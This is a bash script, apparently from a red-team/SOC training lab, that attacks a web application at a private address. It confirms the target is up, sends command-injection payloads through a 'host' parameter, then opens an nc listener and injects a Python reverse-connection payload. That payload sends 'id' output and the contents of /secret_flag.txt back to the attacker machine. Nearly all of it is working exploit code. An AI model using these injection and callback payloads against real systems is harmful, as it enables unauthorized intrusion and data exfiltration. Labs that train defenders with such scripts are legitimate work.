#!/bin/bash
set -e

WEB_TARGET="172.20.20.20"
KALI_IP="172.20.10.100"
REVERSE_PORT="4444"

echo "========================================================================"
echo " [SCENARIO 1] Web Application Exploitation & Reverse Shell"
echo " MITRE ATT&CK: T1190 (Exploit Public-Facing App) -> T1059.004 (Unix Shell)"
echo "========================================================================"

echo "[*] Step 1: Testing connectivity to target web service (http://$WEB_TARGET:80)..."
curl -s --connect-timeout 3 "http://$WEB_TARGET/" > /dev/null && echo "[+] Web server online and responsive."

echo ""
echo "[*] Step 2: Sending benign baseline request..."
curl -s "http://$WEB_TARGET/?host=127.0.0.1" | grep -E "PING|bytes from" | head -n 2 || true

echo ""
echo "[*] Step 3: Injecting OS command via unvalidated input parameters..."
echo "[*] Injected Payload: ; id; uname -a; whoami"
curl -s -G "http://$WEB_TARGET/" --data-urlencode "host=127.0.0.1; id; uname -a; whoami" | grep -A 5 "<pre>" || true

echo ""
echo "[*] Step 4: Spawning listener on port $REVERSE_PORT & delivering genuine reverse shell payload..."
# Start real reverse shell listener collecting output
rm -f /tmp/rev_output.txt
nc -lvnp $REVERSE_PORT -w 4 > /tmp/rev_output.txt 2>&1 &
NC_PID=$!
sleep 1

# Payload executes commands directly back through socket
PAYLOAD="127.0.0.1; python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"$KALI_IP\",$REVERSE_PORT));s.sendall(b\"[+] REVERSE SHELL ESTABLISHED\\n\" + subprocess.check_output([\"id\"]) + subprocess.check_output([\"cat\",\"/secret_flag.txt\"]) + b\"\\n\");s.close()'"

curl -s -G "http://$WEB_TARGET/" --data-urlencode "host=$PAYLOAD" > /dev/null 2>&1 || true

# Wait for reverse shell to complete
wait $NC_PID 2>/dev/null || true

if [ -s /tmp/rev_output.txt ]; then
    echo -e "\n[+] REVERSE SHELL SESSION CAPTURED VIA PORT $REVERSE_PORT:"
    cat /tmp/rev_output.txt | head -n 10
else
    echo "[*] Shell delivered (check listener logs / container state)."
fi

echo ""
echo "[+] Scenario 1 Complete. Check Blue SOC Dashboard (:8443) for Command Injection alerts!"
